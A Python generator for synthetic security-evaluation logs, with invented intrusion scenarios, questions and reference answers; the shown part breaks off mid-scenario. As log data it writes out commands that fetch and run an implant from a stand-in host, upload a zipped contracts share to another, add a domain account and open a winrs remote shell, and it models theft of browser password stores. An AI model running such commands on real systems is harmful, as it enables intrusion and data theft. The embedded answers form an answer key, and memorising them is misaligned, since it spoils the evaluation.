#!/usr/bin/env python3
"""Write four synthetic evaluation logs, each with six goals (public: everything in them is invented).

  python3 tools/make_eval_logs_g.py --out data/eval3

web_form (Wexcombe Outdoor, tent hire, 2026-12-01 12:30-17:00): a page dropped through the returns form makes the
  web server WEX-IIS1 run commands. It fetches formfix.exe, which keeps in touch with 203.0.113.221 and makes the domain
  account wx.stocktake. With it the intruder opens a remote shell on the file server WEX-DOCS1, packs the contracts
  into season27.zip and uploads them to 192.0.2.244.
saved_logins (Ludlow Street Playhouse, 2026-12-02 08:00-12:30): the box office (hwinslade, LSP-BOX2) downloads
  CuePointSetup.exe. Its helper cuepoint.exe copies the password stores of three browsers, zips them and sends them to
  192.0.2.219. Later 203.0.113.246 logs in to lsp-tickets as hwinslade, twice; lsp-media does not know the user.
test_account (Halden Dental Works, 2026-12-03 10:00-14:30): crownsoft-test, left behind by the supplier of the order
  system, is used from the dispatch PC HDW-DISP2 (nkaspar): on hdw-orders, from there on hdw-scans, and on the milling
  controller HDW-MILL1, where price and shade tables are replaced and the queue service is restarted.
audit_day (Tarn Valley Housing, 2026-12-04 08:00-12:45): nothing bad. The auditors are in: an announced port check from
  TVH-SEC1, eight password resets in a row at the service desk, a bulk copy of tenancy files to a review share, and
  two visitor PCs that read the ledger and the document store with a read-only account.

Each folder gets incident.jsonl, goals.json and truth.json (see eval_log.py). Deterministic. Addresses are private
(10/8) or documentation ranges (RFC 5737).
"""
from __future__ import annotations

import argparse
import sys
from dataclasses import dataclass
from datetime import datetime, timedelta
from pathlib import Path
from typing import NamedTuple

from eval_log import EvalLog, Goal, Host, Part, Scenario, lines_where, problems, write

SYSTEM = r"NT AUTHORITY\SYSTEM"
S32 = r"C:\Windows\System32" + "\\"
PF = r"C:\Program Files" + "\\"
OFFICE = PF + r"Microsoft Office\root\Office16" + "\\"
EXE = {
    "explorer": r"C:\Windows\explorer.exe", "userinit": S32 + "userinit.exe", "services": S32 + "services.exe",
    "svchost": S32 + "svchost.exe", "lsass": S32 + "lsass.exe", "spoolsv": S32 + "spoolsv.exe", "cmd": S32 + "cmd.exe",
    "indexer": S32 + "SearchIndexer.exe", "system": "System",
    "defender": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.5-0\MsMpEng.exe",
    "chrome": PF + r"Google\Chrome\Application\chrome.exe", "firefox": PF + r"Mozilla Firefox\firefox.exe",
    "edge": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
    "outlook": OFFICE + "OUTLOOK.EXE", "word": OFFICE + "WINWORD.EXE", "excel": OFFICE + "EXCEL.EXE",
    "onedrive": r"C:\Users\{u}\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
    "ssh": S32 + r"OpenSSH\ssh.exe",
    "sftp": S32 + r"OpenSSH\sftp.exe", "sshd": S32 + r"OpenSSH\sshd.exe", "sftp-server": S32 + r"OpenSSH\sftp-server.exe",
    "winscp": r"C:\Program Files (x86)\WinSCP\WinSCP.exe", "w3wp": S32 + r"inetsrv\w3wp.exe",
    "reader": PF + r"Adobe\Acrobat DC\Acrobat\Acrobat.exe", "servermanager": S32 + "ServerManager.exe",
}
SYS_PROGRAMS = {"services", "svchost", "lsass", "spoolsv", "indexer", "defender", "system", "sshd"}
DLLS = ["winhttp", "crypt32", "bcrypt", "mswsock", "dnsapi", "propsys", "uxtheme", "dwmapi", "wldp", "msctf", "version",
        "ncrypt", "cryptnet", "winmm", "oleacc", "wintrust", "netprofm", "winspool.drv", "dxgi", "wtsapi32"]
# short-lived helpers Windows starts all day: program, arguments, parent
HELPERS = [("RuntimeBroker.exe", "-Embedding", "svchost"), ("dllhost.exe", "/Processid:{{{g}}}", "svchost"),
           ("backgroundTaskHost.exe", "-ServerName:App.AppX{g}.mca", "svchost"),
           ("smartscreen.exe", "-Embedding", "svchost"),
           ("SearchProtocolHost.exe", "Global\\UsGthrFltPipeMssGthrPipe{n}_", "indexer"), ("taskhostw.exe", "", "svchost")]


@dataclass(frozen=True)
class Pc(Host):
    """A Windows machine: who works on it (empty: a server), and the company program in use there."""
    user: str = ""
    browser: str = "chrome"
    tool: str = ""          # path
    tool_at: tuple = ()     # the address and port it talks to
    tool_file: str = ""     # a file it writes, with {n}
    docs: tuple = ()
    guest: bool = False     # no mail program and no OneDrive


@dataclass(frozen=True)
class Site:
    dns: str
    mail: str
    update: str
    share: str
    printer: str
    web: tuple              # outside addresses people visit


class Proc(NamedTuple):
    image: str
    key: tuple
    user: str


class Day(EvalLog):
    """An EvalLog with a company around it. Programs that run all day are named by their word in EXE (or "tool"),
    short-lived ones by the Proc that `run` returns. Events outside the window are dropped."""

    def __init__(self, seed: int, date: str, start: tuple[int, int], end: tuple[int, int], site: Site):
        super().__init__(seed, datetime.strptime(date, "%Y-%m-%d"))
        self.start, self.end, self.site, self.runs = self.at(*start), self.at(*end), site, 0

    @property
    def window(self) -> tuple[str, str]:
        return f"{self.start:%Y-%m-%d %H:%M}", f"{self.end:%Y-%m-%d %H:%M}"

    def pid(self, key: tuple) -> int:
        while key not in self.pids:
            if (p := self.rng.randrange(1000, 20000) // 4 * 4) not in self.pids.values():
                self.pids[key] = p
        return self.pids[key]

    def _event(self, t, host, code, fields) -> None:
        if self.start <= t < self.end:
            super()._event(t, host, code, fields)

    def sshd(self, t, host, msg) -> None:
        if self.start <= t < self.end:
            super().sshd(t, host, msg)

    def proc(self, pc: Pc, p: str | Proc) -> Proc:
        if isinstance(p, Proc):
            return p
        path = pc.tool if p == "tool" else EXE[p].replace("{u}", pc.user.split("\\")[-1])
        return Proc(path, (pc.name, p), SYSTEM if p in SYS_PROGRAMS or not pc.user else pc.user)

    def run(self, t: datetime, pc: Pc, program: str | Proc, args: str = "", parent: str | Proc = "explorer", user: str = "",
            cmd: str = "") -> Proc:
        """Start a program: a word of EXE or a path gives a new process, a Proc starts that all-day process."""
        par = self.proc(pc, parent)
        if isinstance(program, Proc):
            p = program
        else:
            self.runs += 1
            path = program if "\\" in program else self.proc(pc, program).image
            p = Proc(path, (pc.name, path, self.runs),
                     user or (SYSTEM if par.image == EXE["services"] else pc.user or par.user))
        self.process(t, pc, p.user, p.image, cmd or f'"{p.image}" {args}'.rstrip(), par.image, p.key, par.key)
        return p

    def net(self, t: datetime, pc: Pc, p: str | Proc, dst: str, port: int) -> int:
        """A connection; returns its source port."""
        p = self.proc(pc, p)
        n = len(self.items)
        self.connect(t, pc, p.user, p.image, dst, port, p.key)
        return int(dict(self.items[n][3])["SourcePort"]) if len(self.items) > n else 0

    def load(self, t: datetime, pc: Pc, p: str | Proc, dll: str = "") -> None:
        p, d = self.proc(pc, p), dll or self.rng.choice(DLLS)
        self.dll(t, pc, p.user, p.image, d if "\\" in d else S32 + (d if "." in d else d + ".dll"), p.key)

    def make(self, t: datetime, pc: Pc, p: str | Proc, path: str) -> None:
        p = self.proc(pc, p)
        self.file(t, pc, p.user, p.image, path.replace("{u}", pc.user.split("\\")[-1]), p.key)

    def secs(self, lo: float, hi: float) -> timedelta:
        return timedelta(seconds=self.rng.uniform(lo, hi))

    def hexes(self, n: int) -> str:
        return "".join(self.rng.choice("0123456789abcdef") for _ in range(n))

    # ordinary activity

    def boot(self, pc: Pc, t: datetime) -> datetime:
        """Switch a PC on at t; returns when its user gets to work."""
        for p, args in (("svchost", "-k netsvcs -p"), ("defender", ""), ("spoolsv", ""), ("indexer", "/Embedding")):
            t += self.secs(1, 4)
            self.run(t, pc, self.proc(pc, p), args, "services")
        t += self.secs(15, 40)
        self.run(t, pc, self.proc(pc, "explorer"), "", "userinit", cmd=r"C:\Windows\Explorer.EXE")
        for p in (*(() if pc.guest else ("onedrive", "outlook")), pc.browser, *(("tool",) if pc.tool else ())):
            t += self.secs(8, 50)
            self.run(t, pc, self.proc(pc, p), "/background" if p == "onedrive" else "")
            self.load(t + self.secs(0.2, 1), pc, p)
        return t + self.secs(20, 60)

    def helper(self, t: datetime, pc: Pc) -> None:
        name, args, parent = self.rng.choice(HELPERS)
        self.run(t, pc, S32 + name, args.format(g=self.hexes(12), n=self.rng.randrange(2, 90)), parent)

    def document(self, t: datetime, pc: Pc) -> None:
        """Open a document, and perhaps save it."""
        doc, app = self.rng.choice(pc.docs), self.rng.choice(["word", "excel", "excel", "reader"])
        ext = {"word": "docx", "excel": "xlsx", "reader": "pdf"}[app]
        path = f"C:\\Users\\{pc.user.split(chr(92))[-1]}\\Documents\\{doc} {self.rng.randrange(1, 40)}.{ext}"
        p = self.run(t, pc, app, f'"{path}"',
                     "explorer" if pc.guest else self.rng.choice(["explorer", "explorer", "outlook"]))
        self.load(t + self.secs(0.2, 2), pc, p)
        if app != "reader" and self.rng.random() < 0.7:
            self.make(t + self.secs(60, 500), pc, p, path)

    def desk(self, pc: Pc, start: datetime, end: datetime, step: float = 120, breaks: tuple = ()) -> None:
        """A person at a PC: browsing, mail, documents, shares, the company program, and what Windows does meanwhile."""
        rng, site, t = self.rng, self.site, start
        acts = {"web": 26, "mail": 13, "dns": 10, "share": 8, "tool": 14 if pc.tool else 0, "doc": 6, "load": 8, "helper": 9,
                "file": 7, "cloud": 5, "defender": 4, "print": 2, "update": 1, "logon": 3}
        if pc.guest:
            acts |= {"mail": 0, "cloud": 0, "share": 0}
        own = [pc.browser] + ([] if pc.guest else ["outlook", "onedrive"]) + ["tool"] * bool(pc.tool)
        while (t := t + self.secs(step * 0.2, step * 1.8)) < end:
            if any(a <= t < b for a, b in breaks):
                act = rng.choice(["dns", "helper", "defender"])
            else:
                act = rng.choices(list(acts), list(acts.values()))[0]
            if act == "web":
                self.net(t, pc, pc.browser, rng.choice(site.web), 443)
                if rng.random() < 0.15:
                    self.run(t + self.secs(0.1, 1), pc, pc.browser,
                             f"--type=renderer --lang=en-GB --id={rng.randrange(5, 400)}",
                             pc.browser)
            elif act == "mail":
                self.net(t, pc, "outlook", site.mail, 443)
            elif act == "dns":
                self.net(t, pc, "svchost", site.dns, 53)
            elif act == "share":
                self.net(t, pc, "explorer", site.share, 445)
            elif act == "tool":
                self.net(t, pc, "tool", *pc.tool_at)
            elif act == "doc":
                self.document(t, pc)
            elif act == "load":
                self.load(t, pc, rng.choice(own + ["explorer"]))
            elif act == "helper":
                self.helper(t, pc)
            elif act == "cloud":
                self.net(t, pc, "onedrive", site.web[0], 443)
            elif act == "defender":
                self.make(t, pc, "defender",
                          r"C:\ProgramData\Microsoft\Windows Defender\Scans\mpcache-" + self.hexes(8) + ".bin")
            elif act == "print":
                self.net(t, pc, "spoolsv", site.printer, 9100)
            elif act == "update":
                self.net(t, pc, "svchost", site.update, 8530)
            elif act == "logon":
                self.net(t, pc, "lsass", site.dns, 88)
            elif act == "file":
                doc, n = rng.choice(pc.docs), rng.randrange(1, 40)
                who = rng.choice(own)
                path = {"outlook": f"AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\{doc} {n}.docx",
                        "onedrive": f"OneDrive\\{doc} {n}.xlsx"}.get(who, f"Downloads\\{doc} {n}.pdf")
                self.make(t, pc, who, pc.tool_file.format(n=rng.randrange(2000, 9000)) if who == "tool"
                          else "C:\\Users\\{u}\\" + path)

    def server(self, pc: Pc, step: float, acts: list) -> None:
        """A Windows server: its own work (acts: functions of the time) and the usual background."""
        usual = [lambda t: self.net(t, pc, "svchost", self.site.dns, 53),
                 lambda t: self.net(t, pc, "lsass", self.site.dns, 88),
                 lambda t: self.load(t, pc, "svchost"), lambda t: self.helper(t, pc),
                 lambda t: self.make(t, pc, "defender", r"C:\ProgramData\Microsoft\Windows Defender\Scans\mpcache-"
                                     + self.hexes(8) + ".bin")]
        t = self.start
        while (t := t + self.secs(step * 0.2, step * 1.8)) < self.end:
            self.rng.choice(usual + acts * 2)(t)

    def session(self, t: datetime, srv: Host, user: str, src: Pc | str, mins: float, how: str = "publickey", wrong: int = 0,
                client: str | Proc = "ssh", parent: str | Proc = "explorer") -> None:
        """An SSH login and its end; from a logged PC also the client there. `wrong`: mistyped passwords before it."""
        ip, port = src if isinstance(src, str) else src.ip, self.port()
        if isinstance(src, Pc):
            if client == "ssh":
                client = self.run(t, src, "ssh", parent=parent, cmd=f"ssh.exe {user}@{srv.name}")
            port = self.net(t + self.secs(0.1, 0.3), src, client, srv.ip, 22)
        t += timedelta(seconds=0.6)
        for _ in range(wrong):
            t += self.secs(4, 9)
            self.sshd(t, srv, f"Failed password for {user} from {ip} port {port} ssh2")
        t += self.secs(3, 8) if how == "password" else timedelta(0)
        self.sshd(t, srv, f"Accepted {how} for {user} from {ip} port {port} ssh2")
        self.sshd(t + timedelta(minutes=mins), srv, f"Received disconnect from {ip} port {port}:11: disconnected by user")

    def jobs(self, srv: Host, user: str, src: str, first: tuple[int, int], every: int) -> None:
        """A key login of a few seconds every so many minutes."""
        t = self.at(*first)
        while t < self.end:
            self.session(t + self.secs(1, 5), srv, user, src, self.rng.uniform(0.05, 0.4))
            t += timedelta(minutes=every)

    def once(self, items: list[tuple]) -> None:
        """Programs started a single time: (hour, minute), PC, path, arguments, parent."""
        for (h, m), pc, path, args, parent in items:
            t = self.at(h, m) + self.secs(1, 55)
            p = self.run(t, pc, path if ":" in path else S32 + path, args, parent)
            if self.rng.random() < 0.5:
                self.load(t + self.secs(0.1, 0.9), pc, p)


def has(*words: str):
    return lambda raw: all(w in raw for w in words)


def web_form(seed: int = 7101) -> Scenario:
    site = Site("10.141.20.5", "10.141.20.9", "10.141.20.7", "10.141.20.24", "10.141.36.200",
                ("203.0.113.131", "203.0.113.136", "203.0.113.142", "203.0.113.150", "203.0.113.163", "192.0.2.195",
                 "192.0.2.199", "192.0.2.203", "192.0.2.210"))
    log = Day(seed, "2026-12-01", (12, 30), (17, 0), site)
    hire = PF + r"Quarterdeck\quarterdeck.exe"
    iis, docs = Pc("WEX-IIS1", "10.141.20.11"), Pc("WEX-DOCS1", "10.141.20.24")
    care = Pc("WEX-PC31", "10.141.32.31", r"WEXCOMBE\mferreira", "firefox", hire, ("10.141.20.40", 5432),
              r"C:\ProgramData\Quarterdeck\hire_{n}.tmp", ("Return note", "Complaint", "Tent care sheet", "Call list"))
    acct = Pc("WEX-PC34", "10.141.32.34", r"WEXCOMBE\ltennant", "edge", hire, ("10.141.20.40", 5432),
              r"C:\ProgramData\Quarterdeck\invoice_{n}.tmp", ("Deposit ledger", "Invoice run", "VAT summary", "Refunds"))
    adm = Pc("WEX-ADM4", "10.141.32.44", r"WEXCOMBE\qbellamy", "chrome",
             docs=("Server list", "Patch notes", "Licence overview", "Cabling"))
    db, relay = Host("wexdb", "10.141.20.40"), Host("wexrelay", "10.141.20.41")
    pool = Proc(EXE["w3wp"], (iis.name, "w3wp"), r"WEXCOMBE\svc-returns")

    log.desk(care, log.start, log.end, 100, ((log.at(13, 0), log.at(13, 32)),))
    log.desk(acct, log.start, log.end, 110, ((log.at(12, 30), log.at(12, 50)),))
    log.desk(adm, log.start, log.end, 120, ((log.at(12, 30), log.at(12, 55)),))
    log.server(iis, 130, [
        lambda t: log.net(t, iis, pool, db.ip, 5432), lambda t: log.load(t, iis, pool),
        lambda t: log.net(t, iis, pool, site.mail, 25),
        lambda t: log.make(t, iis, pool, rf"D:\Sites\returns\uploads\rma-{log.rng.randrange(7500, 7730)}."
                           + log.rng.choice(["jpg", "jpg", "pdf", "png"]))])
    log.server(docs, 160, [lambda t: log.make(t, docs, "system", "E:\\Shares\\" + log.rng.choice(
        ["Orders\\order_", "Stock\\count_", "Repairs\\ticket_"]) + f"{log.rng.randrange(1000, 9000)}.xlsx")])
    for k in range(9):  # the admin's server console looks at both servers
        for srv in (iis, docs):
            log.net(log.at(13, 10 + 24 * k) + log.secs(0, 50), adm, "servermanager", srv.ip, 5985)
    for h, m in ((13, 0), (15, 0)):
        c = log.run(log.at(h, m, 2), iis, "cmd", parent="svchost", cmd=r"cmd.exe /c D:\Jobs\rotate_weblogs.cmd")
        log.make(log.at(h, m, 5), iis, c, rf"D:\Logs\returns_{h}00.log")
    c = log.run(log.at(12, 56, 10), acct, "cmd", cmd=r"cmd.exe /c \\WEX-DOCS1\Start\drives.cmd")
    for k, d in enumerate(("O: \\\\WEX-DOCS1\\Orders", "R: \\\\WEX-DOCS1\\Repairs")):
        log.run(log.at(12, 56, 11 + k), acct, S32 + "net.exe", parent=c, cmd=f"net.exe use {d}")
    p = log.run(log.at(13, 44, 8), adm, S32 + "curl.exe", parent="cmd", cmd="curl.exe -I http://wex-iis1/returns/")
    log.net(log.at(13, 44, 8.4), adm, p, iis.ip, 80)

    log.jobs(db, "stocksum", "10.141.20.60", (12, 35), 30)
    log.jobs(relay, "mailstats", "10.141.20.60", (12, 50), 45)
    log.session(log.at(13, 18, 20), db, "qbellamy", adm, 21)
    log.session(log.at(14, 33, 5), db, "qbellamy", adm, 12, "password", wrong=1)
    log.session(log.at(15, 48, 40), relay, "qbellamy", adm, 17)
    log.session(log.at(13, 26, 12), db, "hlindgren", "10.141.33.18", 14)
    log.session(log.at(15, 33, 31), relay, "tdurand", "10.141.47.6", 6, "password")
    log.session(log.at(16, 21, 3), db, "ymarchetto", "10.141.33.27", 9)
    log.once([
        ((12, 41), care, "SnippingTool.exe", "", "explorer"), ((13, 6), acct, "calc.exe", "", "tool"),
        ((13, 14), adm, "perfmon.exe", "/res", "explorer"),
        ((13, 22), docs, r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\mscorsvw.exe", "-StartupEvent 1c4", "svchost"),
        ((13, 36), acct, "control.exe", "/name Microsoft.DevicesAndPrinters", "explorer"),
        ((13, 52), care, r"C:\Program Files (x86)\Common Files\Java\Java Update\jucheck.exe", "-auto", "explorer"),
        ((13, 58), iis, r"D:\Jobs\sitemapper.exe", "--site returns", "svchost"),
        ((14, 2), adm, "charmap.exe", "", "explorer"),
        ((14, 29), care, PF + r"Mozilla Firefox\plugin-container.exe", "-childID 14 tab", "firefox"),
        ((14, 47), acct, r"C:\Users\ltennant\AppData\Local\Microsoft\OneDrive\Update\OneDriveSetup.exe", "/update",
         "onedrive"),
        ((15, 1), adm, "colorcpl.exe", "", "explorer"), ((15, 18), care, "igfxEM.exe", "", "svchost"),
        ((15, 27), docs, PF + r"Windows Defender\MpCmdRun.exe", "SignatureUpdate", "defender"),
        ((15, 42), acct, "mspaint.exe", r'"C:\Users\ltennant\Pictures\stamp.png"', "outlook"),
        ((15, 57), adm, "winver.exe", "", "explorer"), ((16, 9), iis, "wuauclt.exe", "/detectnow", "svchost"),
        ((16, 26), care, "Magnify.exe", "", "explorer"),
        ((16, 37), acct, PF + r"Windows NT\Accessories\wordpad.exe", r'"C:\Users\ltennant\Documents\parking.rtf"',
         "explorer"),
        ((16, 48), adm, "dxdiag.exe", "", "explorer")])

    # the intrusion: the returns page, the fetched program, the new account, the file server
    bad, sink, new = "203.0.113.221", "192.0.2.244", r"WEXCOMBE\wx.stocktake"
    log.make(log.at(14, 5, 38.2), iis, pool, r"D:\Sites\returns\uploads\rma-7731.aspx")
    for (m, s), line in (((6, 11), "whoami /groups"), ((8, 2), "ipconfig /all"),
                         ((11, 47), r"dir /s D:\Sites\returns\App_Data")):
        c = log.run(log.at(14, m, s), iis, "cmd", parent=pool, cmd="cmd.exe /c " + line)
        if not line.startswith("dir"):
            name, _, args = line.partition(" ")
            log.run(log.at(14, m, s + 0.3), iis, S32 + name + ".exe", parent=c, cmd=f"{name}  {args}")
    fetch = rf"curl.exe -s -o C:\ProgramData\wr\formfix.exe http://{bad}/f/formfix.exe"
    c = log.run(log.at(14, 21, 15), iis, "cmd", parent=pool, cmd="cmd.exe /c " + fetch)
    p = log.run(log.at(14, 21, 15.2), iis, S32 + "curl.exe", parent=c, cmd=fetch)
    log.net(log.at(14, 21, 15.7), iis, p, bad, 80)
    log.make(log.at(14, 21, 16.4), iis, p, r"C:\ProgramData\wr\formfix.exe")
    c = log.run(log.at(14, 24, 30), iis, "cmd", parent=pool, cmd=r"cmd.exe /c start /b C:\ProgramData\wr\formfix.exe")
    fix = log.run(log.at(14, 24, 30.4), iis, r"C:\ProgramData\wr\formfix.exe", parent=c,
                  cmd=r"C:\ProgramData\wr\formfix.exe")
    log.load(log.at(14, 24, 30.9), iis, fix, "winhttp")
    t = log.at(14, 24, 32)
    while t < log.end:
        log.net(t, iis, fix, bad, 443)
        t += timedelta(minutes=9) + log.secs(0, 25)
    for (m, s), args in (((38, 12), "user wx.stocktake * /add /domain"),
                         ((39, 3), 'group "File Server Operators" wx.stocktake /add /domain'),
                         ((39, 40), 'group "Remote Management Users" wx.stocktake /add /domain')):
        log.run(log.at(14, m, s), iis, S32 + "net.exe", parent=fix, cmd="net.exe " + args)
    w = log.run(log.at(14, 52, 6), iis, S32 + "winrs.exe", parent=fix, cmd=rf"winrs.exe -r:WEX-DOCS1 -u:{new} cmd.exe")
    log.net(log.at(14, 52, 6.5), iis, w, docs.ip, 5985)
    shell = log.run(log.at(14, 52, 8), docs, S32 + "winrshost.exe", "-Embedding", "svchost", new)
    c = log.run(log.at(14, 52, 8.6), docs, "cmd", parent=shell, user=new, cmd="cmd.exe")
    p = log.run(log.at(15, 4, 22), docs, S32 + "tar.exe", parent=c, user=new,
                cmd=r"tar.exe -a -c -f C:\PerfLogs\season27.zip E:\Shares\Contracts")
    log.load(log.at(15, 4, 22.3), docs, p, "archiveint")
    log.make(log.at(15, 4, 22.8), docs, p, r"C:\PerfLogs\season27.zip")
    p = log.run(log.at(15, 13, 41), docs, S32 + "curl.exe", parent=c, user=new,
                cmd=rf"curl.exe -s -T C:\PerfLogs\season27.zip https://{sink}/in/")
    for s in (41.4, 95, 163):
        log.net(log.at(15, 13, s), docs, p, sink, 443)

    rows = log.rows()
    on_docs = has("Computer=WEX-DOCS1 ", "User=" + new)
    first = ("whoami", "ipconfig", "App_Data")
    parts = {
        "commands": Part(lines_where(rows, lambda r: "EventID=1 " in r and any(w in r for w in first)), list(first)),
        "implant": Part(lines_where(rows, has("Computer=WEX-IIS1 ", r"wr\formfix.exe")), ["formfix.exe"]),
        "account": Part(lines_where(rows, has(r"System32\net.exe", "wx.stocktake")), ["wx.stocktake"]),
        "jump": Part(lines_where(rows, has("Computer=WEX-IIS1 ", "winrs.exe")), ["winrs.exe"]),
        "landing": Part(lines_where(rows, on_docs), ["winrshost.exe", "tar.exe", "season27.zip", sink]),
        "packed": Part(lines_where(rows, lambda r: on_docs(r) and "tar.exe" in r), ["tar.exe", "wx.stocktake"]),
        "upload": Part(lines_where(rows, lambda r: on_docs(r) and sink in r), [sink]),
    }
    goals = [
        Goal("web-address-g", "value", f"{bad} is on a block list we were sent today. Which of our machines has been "
             "talking to it, and what program was doing that?",
             "Only WEX-IIS1. At 14:21 curl.exe, started by the web application, fetched formfix.exe from it, and from 14:24 "
             "formfix.exe connected to it on port 443 about every nine minutes until the end of the window.", ["implant"],
             bad),
        Goal("web-archive-g", "value", "Who put season27.zip on the documents server, and did it go anywhere from there?",
             r"The account WEXCOMBE\wx.stocktake packed E:\Shares\Contracts into it with tar.exe on WEX-DOCS1 at 15:04 and "
             f"uploaded it with curl.exe to {sink}:443 from 15:13.", ["packed", "upload"], "season27.zip"),
        Goal("web-commands-g", "open", "Has our public website been tricked into running system commands? If so, what were "
             "the first ones and when did it start?",
             "Yes. From 14:06 on WEX-IIS1 the web worker process w3wp.exe (svc-returns) started cmd.exe five times: whoami, "
             "ipconfig, a directory listing, then the download and the start of formfix.exe.", ["commands"]),
        Goal("web-newuser-g", "open", "I need to know about any user accounts that were added this afternoon, including the "
             "groups they were put in.",
             "One: wx.stocktake, a domain account made at 14:38 with net.exe on WEX-IIS1 by formfix.exe, then added to File "
             "Server Operators and Remote Management Users.", ["account"]),
        Goal("web-spread-g", "cross", "Did the break-in stay on the web server? If it reached another computer, explain how "
             "it got across and what happened over there.",
             "It went on to WEX-DOCS1: at 14:52 winrs.exe on WEX-IIS1 opened a remote shell there as wx.stocktake "
             "(winrshost.exe), in which the contracts were packed into season27.zip and uploaded.", ["jump", "landing"]),
        Goal("web-recovery-g", "none", "Before we restore anything: were shadow copies or backups deleted, or recovery "
             "switched off, on one of the Windows machines?",
             "The log shows none of that: no vssadmin, wbadmin, bcdedit or similar was started anywhere.",
             absent=[r"vssadmin|wbadmin|bcdedit|diskshadow|reagentc", r"shadow", r"backup"],
             about=["shadow", "backup", "recovery"]),
    ]
    return Scenario("web_form", "A page dropped through the returns form of WEX-IIS1 runs commands, fetches formfix.exe and "
                    "makes the domain account wx.stocktake; with it the intruder opens a remote shell on WEX-DOCS1, packs "
                    "the contracts and uploads them.", log.window, rows, parts, goals)


def saved_logins(seed: int = 7202) -> Scenario:
    site = Site("10.147.8.5", "10.147.8.9", "10.147.8.7", "10.147.8.15", "10.147.32.200",
                ("203.0.113.132", "203.0.113.139", "203.0.113.147", "203.0.113.158", "203.0.113.166", "192.0.2.194",
                 "192.0.2.198", "192.0.2.208", "192.0.2.226"))
    log = Day(seed, "2026-12-02", (8, 0), (12, 30), site)
    chart = PF + r"HouseChart\housechart.exe"
    box = Pc("LSP-BOX2", "10.147.32.12", r"PLAYHOUSE\hwinslade", "chrome", chart, ("10.147.8.20", 8443),
             r"C:\ProgramData\HouseChart\seats_{n}.dat", ("Group booking", "Till report", "Seat plan", "Waiting list"))
    prog = Pc("LSP-PROG1", "10.147.32.17", r"PLAYHOUSE\amirza", "firefox", chart, ("10.147.8.20", 8443),
              r"C:\ProgramData\HouseChart\season_{n}.dat",
              ("Spring season", "Trailer list", "Artist contract", "Press text"))
    tech = Pc("LSP-TECH1", "10.147.32.23", r"PLAYHOUSE\jtolley", "chrome",
              docs=("Lighting rig", "Switch ports", "Spare parts", "Safety check"))
    ward = Pc("LSP-WARD4", "10.147.32.41", r"PLAYHOUSE\ckoval", "edge",
              docs=("Costume list", "Fitting times", "Fabric order", "Laundry rota"))
    tickets, media = Host("lsp-tickets", "10.147.8.20"), Host("lsp-media", "10.147.8.22")
    breaks = {box: (10, 25), prog: (11, 0), tech: (10, 10), ward: (11, 45)}
    for pc, (h, m), step in ((box, (8, 3), 105), (tech, (8, 9), 130), (prog, (8, 21), 115), (ward, (8, 46), 125)):
        pause = log.at(*breaks[pc])
        log.desk(pc, log.boot(pc, log.at(h, m)), log.end, step, ((pause, pause + timedelta(minutes=15)),))
    for pc in (box, prog, ward):
        log.load(log.at(9, 2) + log.secs(0, 3000), pc, "onedrive", "winsqlite3")

    log.jobs(tickets, "seatfeed", "10.147.8.30", (8, 5), 30)
    log.jobs(media, "clipstore", "10.147.8.30", (8, 17), 40)
    for (h, m), pc, srv, user, mins in (((8, 41), box, tickets, "hwinslade", 8), ((9, 55), prog, media, "amirza", 12),
                                        ((11, 22), prog, media, "amirza", 7)):
        t = log.at(h, m, 12)
        p = log.run(t, pc, "winscp")
        log.session(t + log.secs(9, 15), srv, user, pc, mins, "password", client=p)
    log.session(log.at(8, 33, 40), tickets, "jtolley", tech, 11)
    log.session(log.at(9, 44, 18), media, "jtolley", tech, 23, "password", wrong=1)
    log.session(log.at(12, 4, 55), tickets, "jtolley", tech, 9)
    log.session(log.at(9, 27, 33), media, "dstagg", "10.147.33.70", 13, "password")
    log.session(log.at(10, 19, 8), tickets, "mgarrick", "10.147.61.9", 5)
    log.session(log.at(11, 36, 47), media, "okeane", "10.147.33.82", 18)
    log.once([
        ((8, 39), tech, "msinfo32.exe", "", "explorer"), ((8, 54), box, "osk.exe", "", "explorer"),
        ((9, 1), prog, r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe", "", "svchost"),
        ((9, 8), ward, "wiaacmgr.exe", "/SelectDevice", "explorer"), ((9, 34), tech, "resmon.exe", "", "explorer"),
        ((9, 41), prog, r"C:\Windows\splwow64.exe", "12288", "outlook"),
        ((9, 49), ward, r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", "/ua /installsource core",
         "svchost"),
        ((10, 2), box, "StikyNot.exe", "", "explorer"), ((10, 27), prog, PF + r"Audacity\audacity.exe", "", "explorer"),
        ((10, 33), ward, "PrintIsolationHost.exe", "-Embedding", "svchost"),
        ((10, 50), tech, "eventvwr.exe", "", "explorer"), ((10, 58), ward, "SndVol.exe", "-f", "explorer"),
        ((11, 18), prog, "fontview.exe", r'"C:\Users\amirza\Downloads\Marquee.ttf"', "firefox"),
        ((11, 26), ward, PF + r"ThreadCount\threadcount.exe", "", "explorer"),
        ((11, 33), box, "printui.exe", "/s /t2", "explorer"),
        ((11, 41), tech, PF + r"RigPatch\rigpatch.exe", "", "explorer"),
        ((12, 8), prog, "SoundRecorder.exe", "", "explorer"),
        ((12, 13), box, r"C:\Windows\HelpPane.exe", "-Embedding", "svchost"),
        ((12, 19), tech, "mblctr.exe", "", "explorer")])

    # the theft: a download at the box office, three browsers' password stores, a zip; then the login from outside
    sink, stranger, local = "192.0.2.219", "203.0.113.246", r"C:\Users\hwinslade\AppData\Local" + "\\"
    setup, tmp = r"C:\Users\hwinslade\Downloads\CuePointSetup.exe", local + r"Temp\cp_7f1a"
    log.net(log.at(9, 12, 20), box, "chrome", "203.0.113.188", 443)
    log.make(log.at(9, 12, 41), box, "chrome", setup)
    s = log.run(log.at(9, 14, 3), box, setup)
    helper = local + r"CuePoint\cuepoint.exe"
    log.make(log.at(9, 14, 9), box, s, helper)
    p = log.run(log.at(9, 14, 12), box, helper, "--first-run", s)
    log.load(log.at(9, 14, 12.6), box, p, "winsqlite3")
    log.load(log.at(9, 14, 13), box, p, "crypt32")
    for sec, name in ((31, "chrome_Login Data"), (33, "edge_Login Data"), (36, "firefox_logins.json"),
                      (36.4, "firefox_key4.db")):
        log.make(log.at(9, 17, sec), box, p, rf"{tmp}\{name}")
    log.make(log.at(9, 18, 2), box, p, tmp + ".zip")
    for sec in (9, 31, 58):
